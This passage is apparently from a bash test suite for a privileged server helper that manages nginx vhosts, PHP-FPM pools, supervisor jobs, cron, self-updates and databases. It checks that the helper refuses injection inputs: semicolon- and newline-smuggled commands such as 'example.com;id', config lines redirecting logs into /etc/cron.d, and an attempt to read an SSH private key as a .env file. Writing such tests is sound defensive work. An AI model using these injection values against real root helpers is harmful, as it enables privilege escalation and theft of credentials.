ok "vhost root in the site user's home" "root /srv/eeploi/shop_example/shop.example/current/public;" vhost-write shop.example shop_example 8.4
refuse "vhost socket from the PHP version" "invalid PHP version" vhost-write shop.example shop_example '8.4-fpm.sock;/tmp/evil'
# ssl-include-write: gone; take-over backups are made and restored by root (vhost-backup, vhost-restore).
IN=$'access_log /etc/cron.d/x;\n' refuse "ssl include from stdin" "unknown subcommand" ssl-include-write example.com
refuse "vhost-read gone" "unknown subcommand" vhost-read example.com
refuse "ssl-read gone" "unknown subcommand" ssl-read example.com.key
# supervisor-write: built from arguments; one command line, log in /var/log/supervisor.
IN=$'[program:eeploi-example.com-a]\ncommand=id\nuser=eeploi\nstdout_logfile=/etc/cron.d/x\n' refuse "supervisor config from stdin" "usage" supervisor-write eeploi-example.com-a
IN=$'id\nstdout_logfile=/etc/cron.d/x' refuse "supervisor extra line" "one line" supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
IN='php artisan horizon' ok "supervisor log in /var/log/supervisor" "stdout_logfile=/var/log/supervisor/eeploi/shop_example/eeploi-shop.example-a.log" supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
IN='php artisan horizon' ok "supervisor as the site user" "user=shop_example" supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
# A stop, and the kill after stopwaitsecs, reach the worker's whole process group (D-51).
for line in stopasgroup=true killasgroup=true; do
  IN='php artisan horizon' ok "supervisor stops the whole group: $line" $'\n'"  $line"$'\n' \
    supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
done
# storage-copy and env-install: root only reads from /home/ploi or /home/forge; the site user writes.
refuse "storage from own home" "source must be in /home/ploi or /home/forge" storage-copy /home/eeploi/a/storage $SITE/storage shop_example
refuse "env from own home" "source must be in /home/ploi or /home/forge" env-install /home/eeploi/a/.env $SITE/.env shop_example
refuse "env from a site home" "source must be in /home/ploi or /home/forge" env-install /srv/eeploi/shop_www/www.shop.example/.env $SITE/.env shop_example
lacks "env not written by root" "install -o" env-install /home/ploi/a/.env $SITE/.env shop_example
lacks "storage not written by root" "rsync" storage-copy /home/ploi/a/storage $SITE/storage shop_example
# self-update: only a newer version than the installed one.
BIN="$WORK/keyed-helper" refuse "downgrade" "only a newer version" self-update 0.9.9
# crontab: only ploi or forge jobs in their home; restore adds back only those lines.
IN=$'17 * * * * root cd / && run-parts --report /etc/cron.hourly\n' refuse "system cron line" "only ploi or forge jobs" crontab-remove-lines example.com
IN=$'* * * * * ploi php /etc/x/artisan schedule:run\n' refuse "ploi job outside home" "only ploi or forge jobs" crontab-remove-lines example.com
IN='' refuse "no cron lines" "no lines given" crontab-remove-lines example.com
refuse "crontab-backup gone" "unknown subcommand" crontab-backup example.com
# ssl-write: only a PEM certificate.
IN=$'access_log /etc/cron.d/x;\n' refuse "ssl-write not a certificate" "not one PEM certificate" ssl-write example.com

echo "== second helper audit (2026-11-10)"
# env-install and storage-copy: only a .env file and a storage folder.
refuse "env source not a .env" "source must end in /.env" env-install /home/ploi/.ssh/id_ed25519 $SITE/.env shop_example
refuse "env source .env in the middle" "source must end in /.env" env-install /home/ploi/a/.env/x $SITE/.env shop_example
refuse "env source like .env" "source must end in /.env" env-install /home/forge/a/.env.backup $SITE/.env shop_example
refuse "env source a storage folder" "source must end in /.env" env-install /home/ploi/a/storage $SITE/.env shop_example
refuse "storage source not storage" "source must end in /storage" storage-copy /home/ploi/.ssh $SITE/storage shop_example
refuse "storage source the home" "source must end in /storage" storage-copy /home/forge/a $SITE/storage shop_example
refuse "storage source in storage" "source must end in /storage" storage-copy /home/ploi/a/storage/app $SITE/storage shop_example
refuse "storage source like storage" "source must end in /storage" storage-copy /home/ploi/a/old-storage $SITE/storage shop_example
ok "env from forge" "run: runuser -u forge -- dd if=/home/forge/example.com/.env iflag=nofollow" env-install /home/forge/example.com/.env $SITE/.env shop_example
ok "storage from a deploy folder" "run: runuser -u ploi -- tar -C /home/ploi/a-deploy/storage -cf -" storage-copy /home/ploi/a-deploy/storage $SITE/storage shop_example
# The panel's user reads the source, never root.
ok "env read as ploi" "run: runuser -u ploi -- dd if=/home/ploi/a/.env iflag=nofollow | runuser -u shop_example -- sh -c" env-install /home/ploi/a/.env $SITE/.env shop_example
lacks "env not read by root" "run: dd " env-install /home/ploi/a/.env $SITE/.env shop_example
lacks "storage not read by root" "run: tar " storage-copy /home/forge/a/storage $SITE/storage shop_example
ok "storage read as forge" "run: runuser -u forge -- tar -C /home/forge/a/storage -cf - ." storage-copy /home/forge/a/storage $SITE/storage shop_example
# self-update: strictly newer, compared by number.
BIN="$WORK/keyed-helper" refuse "same version" "only a newer version" self-update "$CUR"
BIN="$WORK/keyed-helper" refuse "older version" "only a newer version" self-update 0.99.99
BIN="$WORK/keyed-helper" refuse "older patch" "only a newer version" self-update 1.1.5
BIN="$WORK/keyed-helper" ok "newer patch" "download:" self-update "$NEXT_PATCH"
BIN="$WORK/keyed-helper" ok "newer minor" "download:" self-update "$NEXT_MINOR"
BIN="$WORK/keyed-helper" ok "newer major" "download:" self-update "$NEXT_MAJOR"
# Pinned versions, so these hold whatever VERSION is: as text, 1.0.10 sorts before 1.0.9.
sed "s#^VERSION=.*#VERSION='1.0.9'#" "$WORK/keyed-helper" > "$WORK/v109-helper"
BIN="$WORK/v109-helper" ok "numbers, not text" "download:" self-update 1.0.10
sed "s#^VERSION=.*#VERSION='1.2.10'#" "$WORK/keyed-helper" > "$WORK/v1210-helper"
BIN="$WORK/v1210-helper" refuse "numbers, not text (older)" "only a newer version" self-update 1.2.9
BIN="$WORK/v1210-helper" ok "numbers, not text (newer)" "download:" self-update 1.2.11
BIN="$WORK/v1210-helper" refuse "numbers, not text (minor)" "only a newer version" self-update 1.1.99
# ssl-csr: the key is made under umask 077.
ok "ssl-csr key private from the start" "run: sh -c umask 077 && exec openssl genpkey" ssl-csr eeploi-example.com
ok "ssl-csr key mode" "run: chmod 600 /etc/nginx/ssl/eeploi-example.com.key" ssl-csr eeploi-example.com
# HOME and locale pinned; curl reads no curlrc.
check "HOME and LC_ALL pinned" grep -qx 'export TMPDIR=/tmp HOME=/root LC_ALL=C' "$HELPER"
BIN="$WORK/keyed-helper" ok "curl without curlrc" "run: curl -q --fail" self-update "$NEWER"

echo "== deploy user from helper.conf"
lacks "default homes have no deploy" "deploy" version
AS=deploy refuse "deploy without config" "run through sudo" version
AS=deploy ETC_DIR="$WORK/etc-conf" ok "deploy from config" "$CUR" version
AS=deploy ETC_DIR="$WORK/etc-conf" ok "deploy copies into a site home" "runuser -u shop_example -- sh -c" env-install /home/ploi/a/.env $SITE/.env shop_example
AS=deploy ETC_DIR="$WORK/etc-conf" refuse "the deploy user is not a site user" "reserved name, not a site user: deploy" env-install /home/ploi/a/.env /home/deploy/a/.env deploy
ETC_DIR="$WORK/etc-conf" refuse "eeploi refused when another user deploys" "run through sudo as the deploy user deploy" version
ETC_DIR="$WORK/etc-badline" refuse "config with another line" "invalid line" version
ETC_DIR="$WORK/etc-root" refuse "config with root" "cannot be root" version
ETC_DIR="$WORK/etc-twice" refuse "config set twice" "set twice" version
ETC_DIR="$WORK/etc-writable" refuse "config writable by others" "untrusted config" version
ETC_DIR="$WORK/etc-link" refuse "config as a link" "untrusted config" version
ETC_DIR="$WORK/etc-inject" refuse "config with a command" "invalid line" version
# Without the dry run the helper runs as the tests do, not as root, so it stops before it reads any file
# ("this user, without the dry run" above): an override can't be seen at work there. Every override is
# read in the dry run's block alone.
check "every override is read in the dry run's block alone" test -z "$(awk '/^if \[ -n "\$DRY" \]; then$/ { b = 1; next }
  b && /^fi$/ { b = 0; next } !b && /EEPLOI_HELPER_/ && !/^[[:space:]]*#/ && !/EEPLOI_HELPER_DRY_RUN/' "$HELPER")"

echo "== firewall-close-22"
ETC_DIR="$WORK/etc-new" ok "with marker" "run: ufw delete allow 22/tcp" firewall-close-22
refuse "without marker" "only runs on a server eeploi created" firewall-close-22
ETC_DIR="$WORK/etc-newwritable" refuse "marker writable by others" "only runs on a server eeploi created" firewall-close-22
ETC_DIR="$WORK/etc-new" refuse "with arguments" "usage" firewall-close-22 now

echo "== nginx user (site-user-create)"
# A new site user: no registry, no user, group or home of that name.
NEW=(site-user-create shop_new new.example)
ok "www-data" "run: setfacl -m u:www-data:x /srv/eeploi/shop_new" "${NEW[@]}"
NGINX="$WORK/nginx-ploi.conf" ok "ploi" "run: setfacl -m u:ploi:x /srv/eeploi/shop_new" "${NEW[@]}"
NGINX="$WORK/nginx-none.conf" ok "no user line" "run: setfacl -m u:www-data:x /srv/eeploi/shop_new" "${NEW[@]}"
NGINX="$WORK/nginx-tab.conf" ok "user line with a tab" "run: setfacl -m u:www-data:x /srv/eeploi/shop_new" "${NEW[@]}"
NGINX="$WORK/nginx-group.conf" ok "user and group" "check: user nginx and group web exist" "${NEW[@]}"
ok "checks the user exists" "check: user www-data and group www-data exist" "${NEW[@]}"
ok "installs acl when missing" "check: setfacl installed, else apt-get install acl" "${NEW[@]}"
NGINX="$WORK/nginx-two.conf" refuse "two user lines" "more than one user line" "${NEW[@]}"
NGINX="$WORK/nginx-root.conf" refuse "nginx as root" "nginx runs as root" "${NEW[@]}"
NGINX="$WORK/nginx-junk.conf" refuse "user line with more" "cannot read the user line" "${NEW[@]}"
NGINX="$WORK/nginx-inject.conf" refuse "user line with a command" "cannot read the user line" "${NEW[@]}"
NGINX="$WORK/missing.conf" refuse "no nginx.conf" "nginx config not found" "${NEW[@]}"
NGINX="$WORK/nginx-group.conf" refuse "the nginx user is reserved" "reserved name, not a site user: nginx" site-user-create nginx new.example
refuse "acl-nginx is gone" "unknown subcommand" acl-nginx

echo "== php-pool-write"
POOL=(php-pool-write 8.4 shop_example)
ok "pool file" "write: /etc/php/8.4/fpm/pool.d/eeploi-shop_example.conf (644)" "${POOL[@]}"
ok "pool name" "[shop_example]" "${POOL[@]}"
ok "pool user" "user = shop_example" "${POOL[@]}"
ok "pool group" "group = shop_example" "${POOL[@]}"
ok "pool socket" "listen = /run/php/php8.4-fpm-shop_example.sock" "${POOL[@]}"
ok "socket owner" "listen.owner = www-data" "${POOL[@]}"
lacks "socket without group access" "listen.group" "${POOL[@]}"
ok "socket for the nginx user only" "  listen.owner = www-data
  listen.mode = 0600" "${POOL[@]}"
NGINX="$WORK/nginx-group.conf" lacks "socket never for the nginx group" "= web" php-pool-write 8.4 shop_example
ok "ondemand" "pm = ondemand
  pm.max_children = 5
  pm.process_idle_timeout = 10s
  pm.max_requests = 500
  request_terminate_timeout = 60" "${POOL[@]}"
ok "upload progress locked off" "  request_terminate_timeout = 60
  php_admin_flag[session.upload_progress.enabled] = off" "${POOL[@]}"
if [ "$(grep -c 'session.upload_progress' <<< "$OUT")" -eq 1 ]; then pass; else failure "upload progress once, in the pool" "$OUT"; fi
ok "opcache ini" "write: /etc/php/8.4/fpm/conf.d/90-eeploi.ini (644)
  ; Written by eeploi-helper (php-pool-write). eeploi rewrites this file, do not edit.
  opcache.validate_permission = 1" "${POOL[@]}"
ok "test before reload" "run: php-fpm8.4 -t" "${POOL[@]}"
ok "reload last" "run: service php8.4-fpm reload" "${POOL[@]}"
ok "pool in the registry" "  POOL=/etc/php/8.4/fpm/pool.d/eeploi-shop_example.conf
write: $WORK/etc-sites/sites/shop_example (644)" "${POOL[@]}"
lacks "no [eeploi] pool" "[eeploi]" "${POOL[@]}"
lacks "no shared pool file" "pool.d/eeploi.conf" "${POOL[@]}"
NGINX="$WORK/nginx-ploi.conf" ok "socket for ploi" "listen.owner = ploi" php-pool-write 8.3 shop_example
AS=deploy ETC_DIR="$WORK/etc-conf" lacks "pool never as the deploy user" "user = deploy" "${POOL[@]}"
refuse "pool version" "invalid PHP version" php-pool-write '8.4/../../x' shop_example
refuse "pool version missing" "usage" php-pool-write
refuse "pool without a user" "usage" php-pool-write 8.4
refuse "pool two versions" "usage" php-pool-write 8.3 8.4 shop_example
refuse "pool for an unlisted user" "alex_web is not an eeploi site user" php-pool-write 8.4 alex_web
refuse "pool for the deploy user" "reserved name, not a site user: eeploi" php-pool-write 8.4 eeploi
NGINX="$WORK/nginx-root.conf" refuse "pool with nginx as root" "nginx runs as root" "${POOL[@]}"

echo "== vhost-set-socket"
SOCK=/run/php/php8.4-fpm-shop_example.sock
ok "to the site's socket" "fastcgi_pass unix:$SOCK;" vhost-set-socket shop.example /var/run/php/php8.4-fpm.sock $SOCK
ok "only the exact line" 'fastcgi_pass unix:/var/run/php/php8\.4-fpm\.sock;' vhost-set-socket shop.example /var/run/php/php8.4-fpm.sock $SOCK
ok "nginx -t" "run: nginx -t" vhost-set-socket shop.example /var/run/php/php8.4-fpm.sock $SOCK
lacks "no reload: the caller reloads once, after the whole swap" "reload" vhost-set-socket shop.example /var/run/php/php8.4-fpm.sock $SOCK
refuse "no switch back to a panel socket" "invalid PHP-FPM socket: /var/run/php/php8.4-fpm.sock (the new socket is the pool of the site user of shop.example)" \
  vhost-set-socket shop.example $SOCK /var/run/php/php8.4-fpm.sock
ok "run/php default" "unix:/run/php/php8.3-fpm-shop_example.sock;" vhost-set-socket shop.example /run/php/php8.3-fpm.sock /run/php/php8.3-fpm-shop_example.sock
refuse "no default socket as the new one, for any domain" "the new socket is the pool of the site user of example.com" \
  vhost-set-socket example.com /var/run/php/php8.4-fpm.sock /run/php/php8.4-fpm.sock
# From-sockets a takeover switches away from: the default, eeploi 1.0.1's pool, a panel's pool per user,
# and the site's own pool of another PHP version. None of them is ever a new socket.
for from in /run/php/php8.4-fpm.sock /var/run/php/php8.3-fpm.sock /run/php/php8.4-fpm-eeploi.sock \
  /run/php/php8.4-fpm-forge.sock /run/php/php8.3-fpm-shop-user.sock; do
  ok "from-socket $from" "fastcgi_pass unix:$SOCK;" vhost-set-socket shop.example "$from" $SOCK
  refuse "never a new socket: $from" "invalid PHP-FPM socket: $from" vhost-set-socket shop.example $SOCK "$from"
done
ok "from the site's own pool of another PHP version" "fastcgi_pass unix:$SOCK;" vhost-set-socket shop.example /run/php/php8.3-fpm-shop_example.sock $SOCK
ok "to the site's own pool of another PHP version" "fastcgi_pass unix:/run/php/php8.3-fpm-shop_example.sock;" \
  vhost-set-socket shop.example $SOCK /run/php/php8.3-fpm-shop_example.sock
refuse "from-socket of an unlisted domain's site" "(shop_example is not the eeploi site user of other.example)" \
  vhost-set-socket other.example /run/php/php8.4-fpm-shop_example.sock /run/php/php8.4-fpm-shop_other.sock
refuse "from-socket outside /run/php" "invalid PHP-FPM socket: /tmp/php8.4-fpm.sock" vhost-set-socket shop.example /tmp/php8.4-fpm.sock $SOCK
refuse "socket elsewhere" "invalid PHP-FPM socket" vhost-set-socket example.com /var/run/php/php8.4-fpm.sock /tmp/evil.sock
refuse "socket with .." "invalid PHP-FPM socket" vhost-set-socket example.com /run/php/../php8.4-fpm.sock $SOCK
refuse "socket with a semicolon" "invalid PHP-FPM socket" vhost-set-socket example.com '/run/php/php8.4-fpm.sock;' $SOCK
refuse "socket other pool" "invalid PHP-FPM socket" vhost-set-socket example.com /run/php/php8.4-fpm.sock /run/php/php8.4-fpm-root.sock
refuse "socket of the old eeploi pool" "invalid PHP-FPM socket" vhost-set-socket example.com /run/php/php8.4-fpm.sock /run/php/php8.4-fpm-eeploi.sock
refuse "socket of an unlisted user" "invalid PHP-FPM socket: /run/php/php8.4-fpm-alex_web.sock (alex_web is not the eeploi site user of example.com)" \
  vhost-set-socket example.com /run/php/php8.4-fpm.sock /run/php/php8.4-fpm-alex_web.sock
refuse "socket of another domain's site user" "invalid PHP-FPM socket: $SOCK (shop_example is not the eeploi site user of other.example)" \
  vhost-set-socket other.example /run/php/php8.4-fpm.sock $SOCK
refuse "socket of a site user for an unlisted domain" "(shop_example is not the eeploi site user of example.com)" \
  vhost-set-socket example.com /run/php/php8.4-fpm.sock $SOCK
refuse "from-socket of another domain's site user" "(shop_example is not the eeploi site user of other.example)" \
  vhost-set-socket other.example $SOCK /run/php/php8.4-fpm.sock
AS=ploi refuse "site socket from ploi" "run through sudo as the deploy user eeploi" vhost-set-socket shop.example /run/php/php8.4-fpm.sock $SOCK
refuse "socket of a listed user in sudo" "invalid PHP-FPM socket" vhost-set-socket example.com /run/php/php8.4-fpm.sock /run/php/php8.4-fpm-shop_sudo.sock
refuse "same socket" "same socket" vhost-set-socket shop.example $SOCK $SOCK
refuse "socket domain" "invalid domain" vhost-set-socket 'example.com;id' /run/php/php8.4-fpm.sock $SOCK
refuse "socket arguments" "usage" vhost-set-socket example.com /run/php/php8.4-fpm.sock

echo "== self-update"
sed "s#^PUBKEY=.*#PUBKEY='RWS...REPLACE_WITH_RELEASE_KEY'#" "$HELPER" > "$WORK/placeholder-helper"
BIN="$WORK/placeholder-helper" refuse "placeholder key" "PUBKEY is the placeholder" self-update "$NEWER"
ok "verify with the release key" "run: minisign -V -H -q -P $(sed -n "s/^PUBKEY='\\(.*\\)'$/\\1/p" "$HELPER")" self-update "$NEWER"
refuse "bad version" "invalid version" self-update 1.2
refuse "version with v" "invalid version" self-update v1.2.3
refuse "version with leading zero" "invalid version" self-update 01.2.3
refuse "version with suffix" "invalid version" self-update 1.2.3-beta
refuse "version with a path" "invalid version" self-update '1.2.3/../../x'
refuse "version with a newline" "invalid version" self-update $'1.2.3\nid'
refuse "no version" "usage" self-update
BIN="$WORK/keyed-helper" ok "download url" "download: https://github.com/eeploi/helper/releases/download/v$NEWER/eeploi-helper" self-update "$NEWER"
BIN="$WORK/keyed-helper" ok "signature url" "download: https://github.com/eeploi/helper/releases/download/v$NEWER/eeploi-helper.minisig" self-update "$NEWER"
BIN="$WORK/keyed-helper" ok "verify with the built-in key" "run: minisign -V -H -q -P $FAKE_KEY" self-update "$NEWER"
# Only a prehashed (ED) signature: every check runs minisign with VERIFY (-H), which the dry runs print and
# recipe-run's legacy signature test runs for real; bin/release checks through its own verify, with -H too.
check "one set of minisign flags, with -H" grep -qxF 'VERIFY=(-V -H -q)' "$HELPER"
# Every line that runs $MINISIGN runs it with VERIFY, and no minisign command is written out with its own flags.
check "every minisign run uses it" test "$(grep -F "\"${D}MINISIGN\"" "$HELPER" | grep -vF -e "command -v \"${D}MINISIGN\"" -e "(\"${D}MINISIGN\"" \
  | grep -cvF "\"${D}MINISIGN\" \"${D}{VERIFY[@]}\"")" -eq 0
check "no minisign flags outside VERIFY" test "$(grep -cE '(^|[^A-Za-z_])minisign +-' "$HELPER")" -eq 0
check "bin/release verifies with -H" grep -qF 'verify() { minisign -V -H -p minisign.pub "$@"; }' "$ROOT/bin/release"
check "bin/release has no other check" test "$(grep -cE 'minisign( +-[A-Za-z]+)* +-[A-Za-z]*V' "$ROOT/bin/release")" -eq 1
BIN="$WORK/keyed-helper" ok "version check" "check: <download>/eeploi-helper --version = $NEWER" self-update "$NEWER"
# The real check runs the new file with --version, outside the dry run.
check "self-update runs --version on the new file" grep -qF "got=${D}(env -i PATH=\"${D}PATH\" bash \"${D}work/eeploi-helper\" --version 2>&1)" "$HELPER"
BIN="$WORK/keyed-helper" ok "install" "install: /usr/local/sbin/eeploi-helper (root:root 755)" self-update "$NEWER"
BIN="$WORK/keyed-helper" refuse "bad version with a key" "invalid version" self-update 1.2.3.4
sed "s#^PUBKEY=.*#PUBKEY='RWQshort'#" "$HELPER" > "$WORK/badkey-helper"
BIN="$WORK/badkey-helper" refuse "malformed key" "invalid release key" self-update "$NEWER"

echo "== db-create"
PW='test-password-1234567890'
# What the checks find on the database server, one file per case (key=count, as the helper reads it):
# mariadb db_exists user_exists user_global user_elsewhere db_others granted [user_socket=0] [socket_plugin=1]
# [tcp_user_exists=0] [tcp_granted=0].
db_state() {
  printf 'mariadb=%s\ndb_exists=%s\nuser_exists=%s\nuser_global=%s\nuser_elsewhere=%s\ndb_others=%s\ngranted=%s\n' "${@:1:7}"
  printf 'user_socket=%s\nsocket_plugin=%s\ntcp_user_exists=%s\ntcp_granted=%s\n' "${8:-0}" "${9:-1}" "${10:-0}" "${11:-0}"
}
# Postgres has no mariadb, socket_plugin or tcp_ line.
pg_state() { db_state "$@" | sed '1d;/^socket_plugin=/d;/^tcp_/d'; }
db_state 0 0 0 0 0 0 0 > "$WORK/db-mysql-fresh"
db_state 1 0 0 0 0 0 0 > "$WORK/db-mariadb-fresh"
db_state 0 1 1 0 0 0 1 0 1 1 1 > "$WORK/db-mysql-done"
db_state 0 0 1 0 0 0 0 0 1 1 0 > "$WORK/db-mysql-user"
db_state 0 0 1 0 0 0 1 0 1 1 1 > "$WORK/db-mysql-dropped"
# A 1.0.0 user: on localhost only. Then a user on 127.0.0.1 without its grant, and one there alone.
db_state 0 1 1 0 0 0 1 > "$WORK/db-mysql-localhost-only"
db_state 1 1 1 0 0 0 1 > "$WORK/db-mariadb-localhost-only"
db_state 0 1 1 0 0 0 1 0 1 1 0 > "$WORK/db-mysql-tcp-nogrant"
db_state 0 0 1 0 0 0 0 > "$WORK/db-mysql-user-localhost-nodb"
db_state 0 0 0 0 0 0 0 0 1 1 0 > "$WORK/db-mysql-tcp-only"
db_state 0 1 0 0 0 0 1 > "$WORK/db-mysql-grant-only"
db_state 0 1 1 0 0 1 0 > "$WORK/db-mysql-taken"
db_state 0 1 1 0 0 1 1 > "$WORK/db-mysql-shared"
db_state 0 1 0 0 0 0 0 > "$WORK/db-mysql-nobody"
db_state 0 0 1 1 0 0 0 > "$WORK/db-mysql-global"
db_state 0 0 1 0 1 0 0 > "$WORK/db-mysql-elsewhere"
pg_state 0 1 1 0 0 0 1 > "$WORK/db-pgsql-done"
pg_state 0 1 1 0 0 1 0 > "$WORK/db-pgsql-taken"
printf 'db_exists=0\nuser_exists=0\nPATH=/tmp\n' > "$WORK/db-junk"
printf 'mariadb=0\ndb_exists=0\nuser_exists=0\n' > "$WORK/db-short"

IN=$PW ok "mysql created" "created: mysql database shop for user shop" db-create mysql shop shop password
IN=$PW ok "mysql through the socket as root" "HOME=/root LC_ALL=C mysql --protocol=socket --user=root" db-create mysql shop shop password
IN=$PW ok "mysql with a clean environment" "run: env -i PATH=" db-create mysql shop shop password
IN=$PW ok "mysql statement log off first" "(SQL on stdin)
  SET SESSION sql_log_off = 1;" db-create mysql shop shop_www socket
IN=$PW ok "mysql user on localhost" "CREATE USER 'shop'@'localhost' IDENTIFIED BY '<password>';" db-create mysql shop shop password
# shellcheck disable=SC2016 # the backticks are literal SQL or a name that must be refused
IN=$PW ok "mysql database utf8mb4" 'CREATE DATABASE `shop_db` CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;' db-create mysql shop_db shop password
# shellcheck disable=SC2016 # the backticks are literal SQL or a name that must be refused
IN=$PW ok "mysql grant on that database only" 'GRANT ALL PRIVILEGES ON `shop\_db`.* TO '"'shop'@'localhost';" db-create mysql shop_db shop password
IN=$PW lacks "mysql no global grant" 'ON *.*' db-create mysql shop_db shop password
IN=$PW ok "mysql checks both grant spellings" "Db IN ('shop_db', 'shop\\\\_db')" db-create mysql shop_db shop password
IN=$PW ok "mariadb client" "LC_ALL=C mariadb --protocol=socket --user=root" db-create mariadb shop shop password
IN=$PW ok "mariadb created" "created: mariadb database shop for user shop" db-create mariadb shop shop password
IN=$PW ok "pgsql as postgres" "runuser -u postgres -- psql -X -q -A -t --no-password -v ON_ERROR_STOP=1 -d postgres" db-create pgsql shop shop password
IN=$PW ok "pgsql statement logs off" "SET log_statement = 'none';
  SET log_min_duration_statement = -1;
  SET log_min_error_statement = 'panic';
  SET pg_stat_statements.track_utility = off;" db-create pgsql shop shop_www socket
IN=$PW ok "pgsql role without rights" "CREATE ROLE \"shop\" LOGIN NOSUPERUSER NOCREATEDB NOCREATEROLE NOREPLICATION NOBYPASSRLS PASSWORD '<password>';" db-create pgsql shop shop password
IN=$PW ok "pgsql database owned by the user" "CREATE DATABASE \"shop_db\" OWNER \"shop\" ENCODING 'UTF8' TEMPLATE template0;" db-create pgsql shop_db shop password
IN=$PW ok "pgsql closed to others" "REVOKE ALL ON DATABASE \"shop_db\" FROM PUBLIC;" db-create pgsql shop_db shop password
IN=$PW ok "pgsql created" "created: pgsql database shop for user shop" db-create pgsql shop shop password
IN=$PW ok "longest names" "created: mysql database a2345678901234567890123456789012 for user $LONG_USER" \
  db-create mysql a2345678901234567890123456789012 "$LONG_USER" socket
IN="$PW"$'\n' ok "password with a trailing newline" "created:" db-create mysql shop shop password
IN='Az09._~+/=-Az09._~+/=-Az09._~+/=-' ok "password with every allowed sign" "created:" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-done" ok "already there" "exists: mysql database shop for user shop, nothing changed" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-done" lacks "already there runs nothing" "run:" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-pgsql-done" ok "pgsql already there" "exists: pgsql database shop for user shop, nothing changed" db-create pgsql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-user" ok "user existed" "(password login, the user existed, its password is unchanged)" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-user" lacks "user existed keeps its password" "CREATE USER" db-create mysql shop shop password
# shellcheck disable=SC2016 # the backticks are literal SQL or a name that must be refused
IN=$PW DBSTATE="$WORK/db-mysql-dropped" ok "grant left from a dropped database" 'CREATE DATABASE `shop`' db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-dropped" lacks "grant not given twice" "GRANT ALL" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-grant-only" ok "user missing for a granted database" "CREATE USER 'shop'@'localhost'" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mariadb-fresh" ok "mariadb state" "created: mariadb" db-create mariadb shop shop password

echo "== db-create password login on localhost and 127.0.0.1"
IN=$PW ok "mysql user on 127.0.0.1" "CREATE USER 'shop'@'127.0.0.1' IDENTIFIED BY '<password>';" db-create mysql shop shop password
# shellcheck disable=SC2016 # the backticks are literal SQL
IN=$PW ok "mysql grant on 127.0.0.1" 'GRANT ALL PRIVILEGES ON `shop\_db`.* TO '"'shop'@'127.0.0.1';" db-create mysql shop_db shop password
IN=$PW DBSTATE="$WORK/db-mariadb-fresh" ok "mariadb user on 127.0.0.1" "CREATE USER 'shop'@'127.0.0.1' IDENTIFIED BY '<password>';" db-create mariadb shop shop password
IN=$PW DBSTATE="$WORK/db-mariadb-fresh" ok "mariadb grant on 127.0.0.1" "TO 'shop'@'127.0.0.1';" db-create mariadb shop shop password
IN=$PW ok "mysql checks the user on 127.0.0.1" "FROM mysql.user WHERE User = 'shop' AND Host = '127.0.0.1';" db-create mysql shop shop password
IN=$PW ok "mysql: the user's own hosts are not others" "NOT (User = 'shop' AND Host IN ('localhost', '127.0.0.1'))" db-create mysql shop shop password
IN=$PW lacks "pgsql has no host" "127.0.0.1" db-create pgsql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-localhost-only" ok "1.0.0 user stays on localhost" "exists: mysql database shop for user shop, nothing changed (password login)" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mariadb-localhost-only" lacks "1.0.0 mariadb user gets no 127.0.0.1 user" "127.0.0.1' IDENTIFIED" db-create mariadb shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-user-localhost-nodb" ok "1.0.0 user, new database: no 127.0.0.1 user" "  SET SESSION sql_log_off = 1;
  CREATE DATABASE \`shop\` CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;
  GRANT ALL PRIVILEGES ON \`shop\`.* TO 'shop'@'localhost';
created: mysql database shop for user shop (password login, the user existed on localhost only, its password is unchanged)" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-tcp-nogrant" ok "127.0.0.1 user without its grant: only the grant" "  SET SESSION sql_log_off = 1;
  GRANT ALL PRIVILEGES ON \`shop\`.* TO 'shop'@'127.0.0.1';
created:" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-tcp-only" refuse "user on 127.0.0.1 only" "user shop exists on 127.0.0.1 only, refusing" db-create mysql shop shop password

echo "== db-create refusals"
IN=$PW refuse "db no arguments" "usage: db-create <engine> <name> <user> <socket|password>" db-create
IN=$PW refuse "db two arguments" "usage" db-create mysql shop
IN=$PW refuse "db three arguments, no login" "usage" db-create mysql shop shop
refuse "db three arguments, no login, no stdin" "usage" db-create mysql shop shop
IN=$PW refuse "db five arguments" "usage" db-create mysql shop shop password "$PW"
for bad in tcp Socket PASSWORD '' 'socket;id' 'socket ' peer none; do
  IN=$PW refuse "login '$bad'" "invalid login: $bad (socket or password)" db-create mysql shop shop "$bad"
done
IN='' refuse "password login with nothing on stdin" "the password on stdin must be 16 to 128 characters" db-create mysql shop shop password
IN=$'\n' refuse "password login with a lone newline" "16 to 128" db-create pgsql shop shop password
IN=' ' refuse "password login with a space" "16 to 128" db-create mariadb shop shop password
for engine in mysql mariadb pgsql; do
  IN='' call db-create "$engine" shop shop password
  if [[ $OUT != *"run:"* && $OUT != *"socket login"* ]]; then pass; else failure "$engine lost password never falls back to socket login" "$OUT"; fi
done
IN=$PW refuse "unknown engine" "invalid database engine: sqlite" db-create sqlite shop shop password
IN=$PW refuse "engine uppercase" "invalid database engine" db-create MySQL shop shop password
IN=$PW refuse "engine postgres" "invalid database engine" db-create postgres shop shop password
IN=$PW refuse "engine with a command" "invalid database engine" db-create 'mysql;id' shop shop password
# shellcheck disable=SC2016 # the backticks are literal SQL or a name that must be refused
for bad in Shop shop-db shop.db 'shop;id' "shop'x" 'shop`x' 'shop"x' 'shop x' 'shop$x' '1shop' '_shop' '' \
  a23456789012345678901234567890123 $'shop\nid' 'shop%' 'sh\op'; do
  IN=$PW refuse "database name '$bad'" "invalid database name" db-create mysql "$bad" shop password
  IN=$PW refuse "user name '$bad'" "invalid user name" db-create pgsql shop "$bad" password
done
